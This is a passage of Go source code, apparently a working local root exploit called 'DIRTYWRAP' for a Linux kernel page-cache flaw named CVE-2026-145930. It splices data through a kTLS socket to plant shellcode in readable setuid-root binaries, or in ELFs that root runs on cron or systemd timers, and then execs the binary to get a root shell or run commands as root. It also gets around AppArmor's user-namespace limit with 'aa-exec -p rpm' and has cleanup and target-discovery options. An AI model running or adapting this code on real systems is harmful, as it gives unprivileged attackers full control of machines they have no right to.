				hints = append(hints, "CONFIG_STATIC_USERMODEHELPER=y (modprobe path is redirected)")
			}
			if strings.Contains(s, "CONFIG_MODULE_SIG_FORCE=y") {
				hints = append(hints, "CONFIG_MODULE_SIG_FORCE=y (unsigned modules are rejected)")
			}
		}
	}
	if len(hints) == 0 {
		return ""
	}
	return "\n[!] kernel hints: " + strings.Join(hints, "; ")
}

// attempt runs the overwrite loop against one target. On success it never
// returns (the target is execed and runs the payload). On failure it evicts the
// target's page cache again (undoing any partial write) and returns an error.
func attempt(info elfInfo, payload []byte, maxStall int, doExec bool) error {
	page := os.Getpagesize()
	f, err := os.Open(info.path)
	if err != nil {
		return err
	}
	defer f.Close()
	targetFD := int(f.Fd())

	fail := func(format string, a ...any) error {
		msg := fmt.Sprintf(format, a...)
		if rerr := fadviseDontNeed(targetFD); rerr != nil {
			msg += fmt.Sprintf(" (page-cache restore failed: %v; run as root: echo 3 > /proc/sys/vm/drop_caches)", rerr)
		} else {
			msg += " (page cache restored)"
		}
		return errors.New(msg)
	}

	// Best-effort restore if the run is interrupted mid-overwrite.
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)
	go func() {
		<-sigCh
		_ = fadviseDontNeed(targetFD)
		fmt.Fprintf(os.Stderr, "\n[!] interrupted - page cache of %s evicted\n", info.path)
		os.Exit(130)
	}()

	// --- kTLS socket: loopback self-connect, then attach the TLS ULP ---------
	sockFD := newLoopbackSocket()

	// Try the tls ULP directly first: the kernel may autoload tls.ko via
	// request_module("tcp-ulp-tls"). If that fails, fall back to the original
	// trick: create a bond interface inside a fresh user+net namespace
	// (autoloads bonding -> tls) and retry.
	// aa-exec -p rpm is only tried when AppArmor restricts unprivileged userns
	// (Ubuntu 24.04+), where the "rpm" profile sidesteps that restriction;
	// elsewhere it would just be an audit DENIED record.
	if err := setsockoptBytes(sockFD, solTCP, tcpULP, []byte("tls")); err != nil {
		unshareBond := "unshare -Urn ip l a x type bond >/dev/null 2>&1"
		shCmd := unshareBond
		if _, lerr := exec.LookPath("aa-exec"); lerr == nil && usernsRestrictedByAppArmor() {
			shCmd = "aa-exec -p rpm " + unshareBond + " || " + unshareBond
		}
		c := exec.Command("/bin/sh", "-c", shCmd)
		_ = c.Run()
		if err2 := setsockoptBytes(sockFD, solTCP, tcpULP, []byte("tls")); err2 != nil {
			die("[!] kTLS unavailable: setsockopt(TCP_ULP, tls) failed: %v (after unshare+bond retry: %v).\n"+
				"[!] tls.ko is not loaded and could not be autoloaded. Note: on Linux <= 6.6 tcp_set_ulp() calls "+
				"request_module(\"tcp-ulp-*\") only if capable(CAP_NET_ADMIN) in the initial user namespace; "+
				"without unprivileged user namespaces the bond fallback cannot run either.%s\n"+
				"[!] Without tls loaded CVE-2026-145930 cannot be triggered on this host "+
				"(no target helps: the page-cache primitive itself needs kTLS).", err, err2, ktlsBlockHint())
		}
	}
	if err := setsockoptBytes(sockFD, solTLS, tlsTX, tlsCryptoInfo); err != nil {
		die("[!] setsockopt(TLS_TX): %v", err)
	}

	// --- plumbing ------------------------------------------------------------
	var p [2]int
	if err := syscall.Pipe(p[:]); err != nil {
		die("[!] pipe: %v", err)
	}
	pipeR, pipeW := p[0], p[1]

	sp, err := syscall.Socketpair(syscall.AF_UNIX, syscall.SOCK_STREAM|syscall.SOCK_CLOEXEC, 0)
	if err != nil {
		die("[!] socketpair: %v", err)
	}
	spA, spB := sp[0], sp[1]

	// One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
	gadgetBuf := make([]byte, 4096)
	gadgetIov := syscall.Iovec{Base: &gadgetBuf[0], Len: 1}

	// Shared state between the main goroutine and the race-route helper.
	var (
		step       atomic.Int32
		payloadBox atomic.Pointer[[]byte]
	)
	initBox := []byte{0x90}
	payloadBox.Store(&initBox)

	go func() {
		// Race route helper: send on `sock` when the main thread cues it.
		for {
			switch step.Load() {
			case 1:
				pb := *payloadBox.Load()
				_ = sendBytes(sockFD, pb[:1], msgMore) // first a single byte
				step.Store(2)
			case 3:
				pb := *payloadBox.Load()
				_ = sendBytes(sockFD, pb, msgMore) // then the full payload
				step.Store(4)
			default:
				runtime.Gosched()
			}
		}
	}()

	// --- main overwrite loop -------------------------------------------------
	deterministic := true
	pos := firstWrongByte(f, info.entryOff, payload)
	if pos == -2 {
		return fail("short read at the payload offset - target layout unexpected")
	}
	stall := 0
	for pos >= 0 {
		// Do at most one page's worth, and never straddle a page boundary.
		n := len(payload) - pos
		if rem := page - int((info.entryOff+int64(pos))%int64(page)); n > rem {
			n = rem
		}

		if deterministic {
			_, _ = syscall.Seek(targetFD, info.entryOff+int64(pos), 0)
			spliceRaw(targetFD, pipeW, n, 0)
			spliceRaw(pipeR, sockFD, n, spliceFMore)
			_ = sendBytes(spA, bytes.Repeat([]byte("C"), 16), 0)
			spliceRaw(spB, pipeW, 16, 0)
			spliceRaw(pipeR, sockFD, 16, spliceFMore)
			_ = sendBytes(sockFD, payload[pos:pos+n], msgMore)
		} else {
			if n > 15 {
				n = 15
			}
			filler := 16 - n
			pb := make([]byte, 0, 1+n)
			pb = append(pb, 0x90)
			pb = append(pb, payload[pos:pos+n]...)
			payloadBox.Store(&pb)
			step.Store(1)
			for step.Load() != 2 {
				runtime.Gosched()
			}
			_ = sendBytes(spA, bytes.Repeat([]byte("C"), filler), 0)
			_, _ = syscall.Seek(targetFD, info.entryOff+int64(pos), 0)
			spliceRaw(targetFD, pipeW, n, 0)
			spliceRaw(spB, pipeW, filler, 0)
			vmspliceRaw(pipeW, &gadgetIov, 1, 0)
			step.Store(3)
			spliceRaw(pipeR, sockFD, n+filler+1, 0)
			for step.Load() != 4 {
				runtime.Gosched()
			}
			step.Store(0)
		}

		// Flush the record, then drain anything readable without blocking.
		_ = sendBytes(sockFD, []byte("Z"), 0)
		rbuf := make([]byte, 1<<20)
		_, _, _ = syscall.Recvfrom(sockFD, rbuf, msgDontwait)

		nxt := firstWrongByte(f, info.entryOff, payload)
		if nxt == -2 {
			return fail("short read mid-loop - aborting")
		}
		if deterministic && nxt == pos {
			deterministic = false
		}
		if nxt == pos {
			stall++
			if maxStall > 0 && stall >= maxStall {
				return fail("no progress after %d passes - giving up (kernel likely patched)", stall)
			}
		} else {
			stall = 0
		}
		pos = nxt
	}

	// Target's page cache now begins with our shellcode.
	if !doExec {
		return nil
	}
	if err := syscall.Exec(info.path, []string{info.path}, os.Environ()); err != nil {
		return fail("exec %s: %v", info.path, err)
	}
	return nil
}

// restoreTargets evicts the clean page-cache pages of the given files
// (FADV_DONTNEED). Disk content is not read or written.
func restoreTargets(paths []string, explicit bool) {
	for _, p := range paths {
		f, err := os.Open(p)
		if err != nil {
			if explicit {
				die("[!] cannot open %s: %v", p, err)
			}
			fmt.Fprintf(os.Stderr, "[-] %s: %v\n", p, err)
			continue
		}
		if err := fadviseDontNeed(int(f.Fd())); err != nil {
			f.Close()
			if explicit {
				die("[!] fadvise(DONTNEED) on %s: %v", p, err)
			}
			fmt.Fprintf(os.Stderr, "[-] %s: fadvise(DONTNEED): %v\n", p, err)
			continue
		}
		f.Close()
		fmt.Printf("[+] page cache dropped for %s\n", p)
	}
}

func listTargets(useClean bool, shellPath string, shellArgs []string, unload []string) {
	targets, unreadable := discoverTargets()
	fmt.Printf("[*] readable setuid-root candidates: %d (skipped, not readable by this user: %d)\n", len(targets), unreadable)
	if len(targets) == 0 && unreadable > 0 {
		fmt.Printf("[!] %d setuid-root binaries found, but all are execute-only (e.g. mode 4711): "+
			"CVE-2026-145930 needs open(O_RDONLY) on the target\n", unreadable)
	}
	okCount := 0
	for _, t := range targets {
		payloadLen := len(legacyPayload)
		if useClean {
			payloadLen = len(buildCleanPayload(shellPath, shellArgs, buildCleanupCmd(t, unload, shellPath, shellArgs)))
		}
		info, err := validateTarget(t, payloadLen)
		if err != nil {
			fmt.Printf("[-] %-44s %v\n", t, err)
			continue
		}
		okCount++
		fmt.Printf("[+] %-44s size=%-8d e_entry=%#x entry_off=%#x\n", t, info.fsize, info.eEntry, info.entryOff)
	}
	fmt.Printf("[*] usable ELF64/x86-64 targets: %d of %d\n", okCount, len(targets))

	sched := discoverScheduledTargets()
	fmt.Printf("[*] scheduled root-executed readable ELF candidates: %d\n", len(sched))
	for _, st := range sched {
		plen := len(legacyPayload)
		if useClean {
			plen = len(buildCleanPayload(shellPath, shellArgs, buildCmdPayload(st.path, unload, "true")))
		}
		info, err := validateTarget(st.path, plen)
		if err != nil {
			fmt.Printf("[-] %-44s %v  (%s)\n", st.path, err, truncate(st.source, 90))
			continue
		}
		fmt.Printf("[+] %-44s size=%-8d e_entry=%#x entry_off=%#x  (%s)\n",
			st.path, info.fsize, info.eEntry, info.entryOff, truncate(st.source, 90))
	}
}

func main() {
	targetDefault := os.Getenv("DIRTYWRAP_TARGET")
	if targetDefault == "" {
		targetDefault = "auto"
	}
	target := flag.String("target", targetDefault, "setuid-root ELF64 target, or \"auto\" (default $DIRTYWRAP_TARGET or auto)")
	shellFlag := flag.String("shell", "", "shell to exec in the payload (default: auto-detect)")
	noClean := flag.Bool("no-clean", false, "use the original 34-byte payload (no page-cache restore, no rmmod)")
	noUnload := flag.Bool("no-unload", false, "do not rmmod bonding/tls after exploitation")
	maxStall := flag.Int("max-stall", 2000, "give up on a candidate after N passes without progress (0 = unlimited)")
	restore := flag.Bool("restore", false, "only drop the target's page cache (FADV_DONTNEED) and exit (\"auto\" = all candidates)")
	list := flag.Bool("list", false, "list discovered setuid-root ELF64 targets and exit")
	cmdFlag := flag.String("cmd", "", "run this shell command as root in the payload (non-interactive) instead of a root shell")
	schedFlag := flag.Bool("sched", false, "target readable ELFs that root runs periodically (cron/systemd timers); requires -cmd")
	flag.Parse()

	if runtime.GOARCH != "amd64" {
		die("[!] host arch is %s, but the embedded shellcode is x86-64 only.", runtime.GOARCH)
	}

	explicitTarget := *target != "auto"

	if *restore {
		var paths []string
		if explicitTarget {
			paths = []string{*target}
		} else {
			var unreadable int
			paths, unreadable = discoverTargets()
			if len(paths) == 0 {
				die("[!] no readable setuid-root candidates found to restore (unreadable setuid binaries: %d)", unreadable)
			}
		}
		restoreTargets(paths, explicitTarget)
		return
	}

	// Modules absent before this run are unloaded by the cleanup command after
	// root is obtained. Unload order: bonding first, then tls.
	var unload []string
	if !*noUnload {
		if !moduleLoaded("bonding") {
			unload = append(unload, "bonding")
		}
		if !moduleLoaded("tls") {
			unload = append(unload, "tls")
		}
	}

	clean := !*noClean
	if !clean && *cmdFlag != "" {
		die("[!] -cmd requires the self-cleaning payload (do not combine with -no-clean)")
	}
	if *schedFlag && !explicitTarget && *cmdFlag == "" {
		die("[!] -sched targets are executed later by root (cron/systemd timer): pass -cmd \"CMD\"")
	}
	shellPath, shellArgs, shErr := findShell(*shellFlag)
	if clean && shErr != nil {
		die("[!] %v", shErr)
	}
	if !clean && !isExecutable("/bin/sh") {
		fmt.Fprintln(os.Stderr, "[-] warning: -no-clean payload hardcodes /bin/sh, which is not available")
	}

	if *list {
		listTargets(clean, shellPath, shellArgs, unload)
		return
	}

	var candidates []string
	if explicitTarget {
		candidates = []string{*target}
	} else if *schedFlag {
		sched := discoverScheduledTargets()
		if len(sched) == 0 {
			die("[!] no readable root-scheduled ELF candidates found (cron/systemd timers)")
		}
		for _, s := range sched {
			fmt.Printf("[*] scheduled target: %s  (%s)\n", s.path, truncate(s.source, 120))
			candidates = append(candidates, s.path)
		}
	} else {
		var unreadable int
		candidates, unreadable = discoverTargets()
		if len(candidates) == 0 {
			hint := ""
			if n := len(discoverScheduledTargets()); n > 0 {
				hint = fmt.Sprintf("\n[!] found %d readable ELF(s) that root runs on a schedule (cron/systemd timers); "+
					"try: -sched -cmd \"CMD\"", n)
			}
			if unreadable > 0 {
				die("[!] %d setuid-root binaries found, but all are not readable by this user "+
					"(execute-only, e.g. mode 4711).\n"+
					"[!] CVE-2026-145930 needs open(O_RDONLY) on the target to splice its page-cache pages;\n"+
					"    on this host the setuid path is blocked. A readable ELF executed by root "+
					"(cron/systemd unit) could be a target instead.%s", unreadable, hint)
			}
			die("[!] no setuid-root ELF64 candidates found; pass -target PATH (or -sched)%s", hint)
		}
	}

	buildPayload := func(t string) []byte {
		if !clean {
			return legacyPayload
		}
		if *cmdFlag != "" {
			return buildCleanPayload(shellPath, shellArgs, buildCmdPayload(t, unload, *cmdFlag))
		}
		return buildCleanPayload(shellPath, shellArgs, buildCleanupCmd(t, unload, shellPath, shellArgs))
	}

	page := os.Getpagesize()
	var lastErr error
	for i, cand := range candidates {
		payload := buildPayload(cand)
		info, err := validateTarget(cand, len(payload))
		if err != nil {
			if explicitTarget {
				die("[!] %v", err)
			}
			fmt.Fprintf(os.Stderr, "[.] skip %s: %v\n", cand, err)
			lastErr = err
			continue
		}
		suid := isSetuidRoot(cand)
		doExec := true
		if !suid {
			if *cmdFlag != "" {
				// Unattended target (e.g. a readable ELF that a systemd timer runs
				// as root): do NOT exec it ourselves - that would run the payload
				// as our own uid and restore the cache before root ever runs it.
				doExec = false
				fmt.Printf("[-] note: %s is not setuid-root - payload is left in page cache; "+
					"it will run as root when root executes this file (cron/systemd timer)\n", cand)
			} else if explicitTarget {
				fmt.Printf("[-] warning: %s has no setuid bit - the page-cache "+
					"overwrite will work, but exec()ing it will not give root\n", cand)
			}
		}
		fmt.Printf("[+] %s: ELF64/x86-64, size=%d, e_entry=%#x, entry file offset=%#x, page size=%d\n",
			cand, info.fsize, info.eEntry, info.entryOff, page)
		if len(candidates) > 1 {
			fmt.Printf("[*] trying candidate %d/%d: %s\n", i+1, len(candidates), cand)
		}
		err = attempt(info, payload, *maxStall, doExec)
		if err == nil && !doExec {
			fmt.Printf("[+] payload written to %s (page cache). Waiting for root to execute it;\n", cand)
			fmt.Println("[*] the command restores the page cache right after it runs. " +
				"Check triggers: systemctl list-timers --all")
			return
		}
		// attempt only returns on failure (it restores the page cache itself).
		if err != nil {
			fmt.Fprintf(os.Stderr, "[.] %s: %v\n", cand, err)
			lastErr = err
			if len(candidates) > 1 {
				fmt.Fprintln(os.Stderr, "[*] trying next candidate...")
			}
			continue
		}
	}
	if lastErr != nil {
		die("[!] all candidates failed; last error: %v", lastErr)
	}
	die("[!] no candidate could be exploited")
}
